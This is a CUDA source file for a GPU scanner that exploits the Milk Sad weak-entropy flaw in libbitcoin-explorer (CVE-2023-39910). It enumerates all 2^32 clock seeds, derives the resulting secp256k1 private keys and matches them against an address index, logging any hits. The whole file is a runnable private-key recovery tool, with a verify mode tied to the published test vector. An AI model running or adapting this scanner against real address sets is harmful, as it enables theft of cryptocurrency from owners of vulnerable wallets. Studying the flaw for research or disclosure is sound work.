// CUDA scanner for the Milk Sad weak-seed (2^32) keyspace.
//
// libbitcoin-explorer 3.x seeded `std::mt19937` with a 32-bit truncated clock
// value and drew 32 entropy bytes through `uniform_int_distribution<uint16_t>`
// (CVE-2023-39910). This scans the `raw` derivation, where that entropy is used
// directly as a secp256k1 scalar -- the path `bx ec-new` takes.
//
// Semantics match weak_entropy_prng.libbitcoin_v36_entropy and
// weak_entropy_wallet.raw_entropy_p2pkh; --verify reproduces the published
// "milk sad wage" test vector entropy for seed 0.
//
// As with the Profanity scanner, the 624-word state is never materialised:
// output i needs mt[i], mt[i+1] and mt[i+397] only, so a 32-byte draw needs
// mt[0..64] and mt[397..461].
//
// Build:  nvcc -O3 -arch=sm_120 -o milksad_cuda milksad_cuda.cu

#include "secp256k1_cuda.cuh"
#include "mt19937_32.cuh"

// raw_entropy_p2pkh: k = entropy mod n, with 0 mapped to 1.
HD bool milksad_raw_key(uint32_t seed, uint8_t key[32]) {
  if (!milksad_entropy(seed, key)) return false;
  reduce_mod_n(key);
  uint8_t nonzero = 0;
  for (int i = 0; i < 32; i++) nonzero |= key[i];
  if (!nonzero) key[31] = 1;
  return true;
}

__global__ void milksad_kernel(uint32_t start, uint32_t count, uint32_t variant_mask,
                               const affine *__restrict__ tbl, const uint32_t *__restrict__ bloom,
                               uint64_t bloom_mask, const uint8_t *__restrict__ records,
                               uint64_t record_count, Hit *hits, uint32_t *hit_count,
                               uint32_t hit_capacity, uint32_t *overflow_count) {
  uint32_t idx = blockIdx.x * blockDim.x + threadIdx.x;
  if (idx >= count) return;
  uint32_t seed = start + idx;
  uint8_t key[32];
  if (!milksad_raw_key(seed, key)) {
    atomicAdd(overflow_count, 1u);
    return;
  }
  check_key(key, seed, variant_mask, tbl, bloom, bloom_mask, records, record_count, hits, hit_count,
            hit_capacity);
}

static void host_verify(const std::vector<affine> &tbl) {
  // Published Milk Sad test vector: seed 0 yields the "milk sad wage ..." mnemonic.
  static const char *EXPECTED_SEED0 = "8c97b7d89adb8bd86c9fa562704ce40ef645627acacf877a9164ecd6125616a5";
  for (uint32_t s = 0; s < 3; s++) {
    uint8_t entropy[32];
    if (!milksad_entropy(s, entropy)) {
      printf("seed=%u draw budget exceeded\n", s);
      continue;
    }
    uint8_t key[32];
    memcpy(key, entropy, 32);
    reduce_mod_n(key);
    jacobian j;
    scalar_mul_g(&j, key, tbl.data());
    affine p;
    j_to_affine(&p, &j);
    uint8_t xb[32];
    for (int i = 0; i < 4; i++)
      for (int b = 0; b < 8; b++) xb[i * 8 + b] = (uint8_t)(p.x.v[3 - i] >> (56 - 8 * b));
    uint8_t comp[33];
    comp[0] = (p.y.v[0] & 1) ? 0x03 : 0x02;
    memcpy(comp + 1, xb, 32);
    uint8_t h[20];
    hash160(comp, 33, h);
    std::string ent = hex_of(entropy, 32);
    printf("seed=%u entropy=%s raw_p2pkh=%s%s\n", s, ent.c_str(), base58check(0, h).c_str(),
           (s == 0 && ent == EXPECTED_SEED0) ? "  [matches published test vector]" : "");
  }
}

int main(int argc, char **argv) {
  std::vector<affine> tbl = build_table();

  if (arg_flag(argc, argv, "--verify")) {
    host_verify(tbl);
    return 0;
  }

  const char *index_path = arg_value(argc, argv, "--index");
  if (!index_path) {
    fprintf(stderr,
            "usage: milksad_cuda --index PATH [--start N] [--count N]\n"
            "                    [--variants comp,uncomp,p2sh] [--out PATH] [--block N] [--verify]\n");
    return 1;
  }

  uint64_t start = arg_value(argc, argv, "--start") ? strtoull(arg_value(argc, argv, "--start"), nullptr, 10) : 0;
  uint64_t count =
      arg_value(argc, argv, "--count") ? strtoull(arg_value(argc, argv, "--count"), nullptr, 10) : (1ULL << 32);
  if (start + count > (1ULL << 32)) count = (1ULL << 32) - start;

  uint32_t variant_mask = 7;
  if (const char *v = arg_value(argc, argv, "--variants"))
    if (!parse_variants(v, &variant_mask)) return 1;

  ScanIndex index;
  if (!index.load(index_path, tbl)) return 1;

  uint32_t *d_overflow = nullptr;
  cuda_check(cudaMalloc(&d_overflow, sizeof(uint32_t)), "malloc overflow");
  cuda_check(cudaMemset(d_overflow, 0, sizeof(uint32_t)), "memset overflow");

  FILE *out = nullptr;
  if (const char *p = arg_value(argc, argv, "--out")) {
    out = fopen(p, "a");
    if (!out) {
      fprintf(stderr, "cannot open %s for append\n", p);
      return 1;
    }
  }

  const uint32_t threads = 256;
  uint64_t chunk =
      arg_value(argc, argv, "--block") ? strtoull(arg_value(argc, argv, "--block"), nullptr, 10) : (1ULL << 24);
  uint32_t reported = 0;
  cudaEvent_t t0, t1;
  cudaEventCreate(&t0);
  cudaEventCreate(&t1);
  cudaEventRecord(t0);

  for (uint64_t done = 0; done < count; done += chunk) {
    uint32_t n = (uint32_t)std::min<uint64_t>(chunk, count - done);
    uint32_t blocks = (n + threads - 1) / threads;
    milksad_kernel<<<blocks, threads>>>((uint32_t)(start + done), n, variant_mask, index.d_tbl, index.d_bloom,
                                        index.bloom_mask, index.d_records, index.record_count, index.d_hits,
                                        index.d_hit_count, ScanIndex::hit_capacity, d_overflow);
    cuda_check(cudaGetLastError(), "kernel launch");
    cuda_check(cudaDeviceSynchronize(), "kernel sync");
    reported = index.drain(reported, out, "seed", false);

    float ms = 0;
    cudaEventRecord(t1);
    cudaEventSynchronize(t1);
    cudaEventElapsedTime(&ms, t0, t1);
    fprintf(stderr, "progress seeds=%llu/%llu rate=%.1f keys/s hits=%u\n",
            (unsigned long long)(done + n), (unsigned long long)count, (double)(done + n) / (ms / 1000.0),
            reported);
  }

  uint32_t overflow = 0;
  cuda_check(cudaMemcpy(&overflow, d_overflow, sizeof(uint32_t), cudaMemcpyDeviceToHost), "copy overflow");
  fprintf(stderr, "seeds skipped for exceeding the %d-output draw budget: %u\n", MT_DRAW_BUDGET, overflow);

  if (out) fclose(out);
  cudaFree(d_overflow);
  index.free_device();
  return 0;
}
